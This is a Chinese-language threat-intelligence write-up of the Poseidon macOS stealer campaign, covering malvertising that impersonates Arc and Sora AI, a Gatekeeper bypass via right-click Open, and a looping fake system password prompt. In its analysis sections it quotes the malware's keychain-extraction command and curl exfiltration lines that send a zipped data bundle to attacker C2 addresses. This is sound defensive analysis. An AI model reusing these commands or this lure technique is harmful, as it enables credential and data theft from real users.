# [事件] Poseidon Stealer 借搜索广告伪造 macOS 软件 DMG 引导右键打开并弹假密码框案

* **攻击类型**：macOS 信息窃密木马（Infostealer）/ 搜索引擎付费广告投毒（Malvertising）+ DMG 右键绕过 Gatekeeper 诱导 + 循环伪造系统密码框诱导
* **活跃时间与地区**：2024 年 6 月（6 月 23 日 XSS 论坛更名 V4 发布，6 月 24 日 Malwarebytes 捕获仿冒 Arc 浏览器广告投放）至 2024 年 8–9 月（eSentire TRU 捕获仿冒 OpenAI Sora AI 投放） · 北美、英国及全球范围（针对 macOS 桌面端用户） · 公开披露指标：Poseidon MaaS 定价 **3,000 美元/月**（限 **15 个**席位），单机文件窃取打包体积上限为 **210 MB**
* **涉事软件与样本**：
  * **恶意家族与作者**：`Poseidon Stealer`（前身为 `OSX.RodStealer`，作者 XSS 论坛账号 `Rodrigo4`，与 `Atomic Stealer / AMOS` 代码高度同源）
  * **仿冒诱饵应用与镜像**：伪装 `Arc` 浏览器安装镜像 `Arc12645413.dmg`（载荷 SHA-256 `c1693ee747e31541919f84dfa89e36ca5b74074044b181656d95d7f40af34a05`）、伪装 OpenAI `Sora AI` 安装镜像 `InstallSoraAI.dmg`（内置可执行/脚本文件 `Setup`）
  * **广告与钓鱼基础设施**：Google 广告主 `"Coles & Co"`（显示所在地英国）、广告展示域 `arcthost[.]org`、高仿下载站 `arc-download[.]com`、DMG 分发域 `zestyahhdog[.]com/Arc12645413[.]dmg`
  * **C2 外传接口与请求头指纹**：`hxxp://79.137.192[.]4/p2p`（请求头 `uuid: 399122bdb9844f7d934631745e22bd06`、`user: H1N1_Group`、`buildid: id777`）、`hxxp://45.93.20[.]174/p2p`（请求头 `uuid: eac4bf9bfd2748888c4a3c639f8c4936`、`user: admin`、`buildid: 1`）
  * **本地归档同源实样**：`AmosStealer` `AppleApp.dmg`（512,808 字节，解压 1,802,752 字节，含 3 个无签名/无公证 Mach-O 与 `osascript` 脚本，SHA-256 `62688cb34bc81e79047cd2fa4ae437c6800a7cdc729035208895f73b7b893db3`；本地归档路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AmosStealer_62688cb34bc8_62688cb34bc81e79047cd2fa4ae437c6800a7cdc729035208895f73b7b893db3.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/AmosStealer_62688cb34bc81e79.dmg`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：地下论坛品牌重塑与 Google 搜索付费广告精准引流

* **行为序列与强迫交互**：
  1. 2024 年 6 月 23 日，此前运作 `OSX.RodStealer` 的作者 `Rodrigo4` 在 XSS 地下黑客论坛编辑发帖，宣布发布 V4 版本并将项目更名为 **Poseidon**（MaaS 订阅价 3,000 美元/月，限额 15 名租户，配套 Web 统计面板与可定制名称、图标、AppleScript 的构建器，新增 Fortinet 与 OpenVPN 配置窃取能力）。
  2. **变体一（2024 年 6 月 24 日 · 仿冒 Arc 浏览器）**：租户利用已通过 Google 身份验证的广告主账号 `"Coles & Co"`（显示所在地英国）投放搜索赞助广告，将展示域名 `arcthost[.]org` 置顶于自然搜索结果上方；用户点击后被重定向至高仿官网 `arc-download[.]com`（仅提供 Mac 版下载入口），进而从 `zestyahhdog[.]com/Arc12645413[.]dmg` 下载恶意磁盘映像。
  3. **变体二（2024 年 8 月 · 仿冒 OpenAI Sora AI）**：eSentire TRU 调查发现的另一起入侵中，受害者同样通过 Google Ads 搜索广告跳转至恶意网页，下载伪装为 OpenAI 视频生成模型桌面端安装包的磁盘映像 `InstallSoraAI.dmg`。
* **真实诱骗原话 / 界面文案**：

> **【XSS 地下论坛 Poseidon V4 招租帖原话（面向犯罪租户）】**
> * `"Цена: 3000 / month"` / `"Количество мест ограничено - 15"` / `"1. Крипт не нужен / 2. MAAS (стоит все у нас) / 3. Гугл алерта нет / 4. Не палится макосом."`（价格：3000/月 / 名额限制 15 个 / 1. 无需免杀加密 / 2. MaaS 全套托管 / 3. 无 Google 拦截告警 / 4. 不被 macOS 检出。）
> * `"Hello everyone, we have released the V4 update and there are quite a lot of new things. The very first thing that catches your eye is the name of the project: Poseidon. Why is that? For PR management. In simple words, people didn’t know who we were."`（大家好，我们发布了 V4 更新，新增了很多内容。首先映入眼帘的是项目名称：Poseidon。为什么改名？为了公关管理。简单来说，之前大家并不知道我们是谁。）
>
> **【仿冒 Arc 浏览器 Google 赞助广告与钓鱼下载页文案】**
> * 搜索广告标题与摘要：`"Arc browser | Arc Browser"` / `"Experience a calmer, more personal internet..."`（Arc 浏览器 | 体验更平静、更个性化的互联网……）
> * 高仿网站 `arc-download[.]com` 主文案：`"Download it on Mac ->"` / `"Arc is the Chrome replacement I've been waiting for."` / `"Download Arc"`（在 Mac 上下载 -> / Arc 正是我一直在等待的 Chrome 替代品。 / 下载 Arc）

![阶段 1 实景（报告原图）：Rodrigo4 在 XSS 地下论坛发布 Poseidon V4 更名与 MaaS 招租帖](../../../../assets/report_screenshots/p2_cred/www-malwarebytes-com-16be205463_c30fa341.png)

![阶段 1 实景（报告原图）：Google 搜索结果中伪冒 Arc 浏览器的付费赞助广告与广告主信息](../../../../assets/report_screenshots/p2_cred/www-malwarebytes-com-16be205463_e2154f16.png)

![阶段 1 实景（报告原图）：仿冒 Arc 浏览器官网的高仿下载页面 arc-download.com](../../../../assets/report_screenshots/p2_cred/www-malwarebytes-com-16be205463_5eec8133.png)

#### 阶段 2：DMG 镜像挂载与图文引导「右键打开」绕过 Gatekeeper

* **行为序列与强迫交互**：
  1. 受害者双击打开下载的 `Arc12645413.dmg`、`InstallSoraAI.dmg` 或同源 `AppleApp.dmg`。由于镜像内主程序未经过苹果官方签名与公证，直接双击会被系统 Gatekeeper 拦截。
  2. 攻击者在 DMG 窗口背景图中植入清晰的两步式图文指导，诱导受害者对着安装包（`Setup` 图标）**点击鼠标右键并选择「打开（Open）」**，借用户主动确认动作绕过 Gatekeeper 防护。
  3. 当用户执行 `Setup` 后，可执行体从二进制中解码以十六进制转义并经自定义 Base64 编码的 AppleScript 载荷；为防止关闭终端终止窃密进程并掩盖异常，载荷随即调用 `disown` 脱离终端会话并执行 `pkill Terminal` 强行关闭终端窗口。
* **真实诱骗原话 / 界面文案**：

> **【同源 DMG 背景引导图文案（`62688cb3` 实样背景图实拍）】**
> * `"1 Right Click on the icon below"`（1 右键点击下方图标：`Setup`）
> * `"2 Click open"`（2 点击打开——配带光标指向 macOS 右键菜单 `Open` 项的示意图）

![阶段 2 实景（本机实拍）：同源实样 AppleApp.dmg 背景图文引导「右键点击 Setup 并选择 Open」绕过 Gatekeeper](../../../../assets/samples/macos/62688cb34bc8_dmg_background.png)

#### 阶段 3：无限循环假系统密码对话框与 `dscl` 口令真伪核验

* **行为序列与强迫交互**：
  1. 后台运行的 AppleScript 进入 `getpwd` 流程，首先尝试通过命令 `security 2>&1 > /dev/null find-generic-password -ga "Chrome" | awk "{print $2}"` 免交互提取 Chrome Safe Storage 钥匙串主密钥；若成功则直接保存为 `writemind` 目录下的 `masterpass-chrome`。
  2. 由于正常情况下读取钥匙串受 macOS 弹窗保护无法静默成功，脚本随即转入死循环弹窗阶段：通过 `osascript` 连续弹出伪造的 macOS 系统认证提示框（同源本地实样 `62688cb3` 明确弹出 `"Required System Upgrade. Please enter passphrase for..."` 并附带 `hidden answer` 密文输入属性），诱使受害者误以为是系统或安装程序所需的正常授权而输入开机登录密码。
  3. 每次提交输入后，脚本调用 `checkvalid(username, password_entered)`（经 `dscl . authonly` 向本地目录服务校验口令有效性）；只有输入正确密码才会停止弹窗并将明文口令保存至 `writemind` 目录下的 `pwd` 文件，否则循环反复弹出直至成功。
* **真实诱骗原话 / 界面文案**：

> **【同源实样 `62688cb3` `osascript` 假系统升级密码框原话】**
> * `"Required System Upgrade. Please enter passphrase for..."`（需要系统升级。请输入口令以……）
>
> **【原文转述话术（eSentire 对 Poseidon `getpwd` 循环弹窗的描述）】**
> * 脚本进入循环不断弹出伪造的系统对话框，诱骗用户在以为是合法系统提示的情况下输入 macOS 登录密码。

#### 阶段 4：本地敏感资产全量收割与分批外传 C2

* **行为序列与强迫交互**：
  1. 取得经核验的本机开机密码后，脚本在 `/tmp/xuyna/`（Poseidon 样本）或 `~/fg:`（`62688cb3` 实样）创建暂存目录并设置 **210 MB** 的采集容量上限，遍历收集：Chromium/Safari 等浏览器凭据与 Cookie、加密货币桌面钱包（Electrum、Coinomi、Exodus、Atomic 等）、Apple Notes 笔记、登录钥匙串数据库（`/Library/Keychains/login.keychain-db`）、Telegram 容器数据、密码管理器（Bitwarden、KeePassXC）、VPN 客户端配置（OpenVPN 与 FortiVPN）、用户照片以及高价值扩展名文件（`docx`、`doc`、`zip`、`wallet`、`key`、`keys`、`jpeg`、`png`、`txt`、`rtf`、`xlx`、`web3`）。
  2. 脚本将收集文件压缩打包为 `/tmp/out.zip`，随后调用 `curl -X POST --data-binary @/tmp/out.zip` 附带自定义 HTTP 头（`uuid`、`user`、`buildid`）将数据外传至攻击者 C2 接口（`hxxp://79.137.192[.]4/p2p` 或 `hxxp://45.93.20[.]174/p2p`）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向受害者的具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **Poseidon 数据外传与钥匙串探测关键命令（Malwarebytes & eSentire 披露）**：
  * **Chrome Safe Storage 主密钥探测命令**：
    ```bash
    security 2>&1 > /dev/null find-generic-password -ga "Chrome" | awk "{print $2}"
    ```
  * **Arc 钓鱼投放样本外传命令（Malwarebytes）**：
    ```applescript
    set result_send to (do shell script "curl -X POST -H \"uuid: 399122bdb9844f7d934631745e22bd06\" -H \"user: H1N1_Group\" -H \"buildid: id777\" --data-binary @/tmp/out.zip http://79.137.192[.]4/p2p")
    ```
  * **Sora AI 诱饵样本外传命令（eSentire）**：
    ```bash
    curl -X POST -H "uuid: eac4bf9bfd2748888c4a3c639f8c4936" -H "user: admin" -H "buildid: 1" --data-binary @/tmp/out.zip hxxp://45.93.20[.]174/p2p
    ```
* **反取证与编码对抗**：
  * 可执行体 `Setup` 将 AppleScript 转为十六进制字符串并使用自定义 Base64 编码隐藏；执行后立即通过 `disown` 与 `pkill Terminal` 切断进程与终端窗口关联。
* **本地实样 `AppleApp.dmg`（`62688cb3`）静态字节特征**：
  * **容器与签名**：512,808 字节 DMG（解压后 1,802,752 字节），内含 3 个无签名、无证书、无 Entitlements 的 Mach-O 文件（`CFBundleExecutable = AppleApp`，导入 `_popen` 与 `_tcc` 符号）以及自带右键引导背景图。
  * **明文 AppleScript 锚点**：包含 `osascript -e 'display dialog "Required System Upgrade[.] Please enter passphrase for...'`（带 `hidden answer`）、`dscl . authonly` 口令校验、Finder 遍历脚本（`set destinationFolderPath to (path to home folder as text) & "fg:"` 与 `set extensionsList to {"txt","rtf","doc","docx","xlx","key","wallet","jpg","png","web3"}`），以及对 `/Library/Keychains/login.keychain-db`、`Google/Chrome/`、Electrum/Coinomi/Exodus/Atomic 钱包和 Telegram 的定向读取。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * ['Poseidon' Mac stealer distributed via Google ads - Malwarebytes](https://www.malwarebytes.com/blog/news/2024/06/poseidon-mac-stealer-distributed-via-google-ads)
  * [Poseidon Stealer Uses Sora AI Lure to Infect macOS | eSentire](https://www.esentire.com/blog/poseidon-stealer-uses-sora-ai-lure-to-infect-macos)
* **真实下载样本**：
  * `AmosStealer`（`AppleApp.dmg`）：SHA-256 `62688cb34bc81e79047cd2fa4ae437c6800a7cdc729035208895f73b7b893db3`（源自 MalwareBazaar 样本池） | 本地归档路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AmosStealer_62688cb34bc8_62688cb34bc81e79047cd2fa4ae437c6800a7cdc729035208895f73b7b893db3.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/AmosStealer_62688cb34bc81e79.dmg`
* [Jamf: Security 360 2025 Mac Report (PDF)](https://media.jamf.com/documents/white_papers/security-360-2025-Mac.pdf)
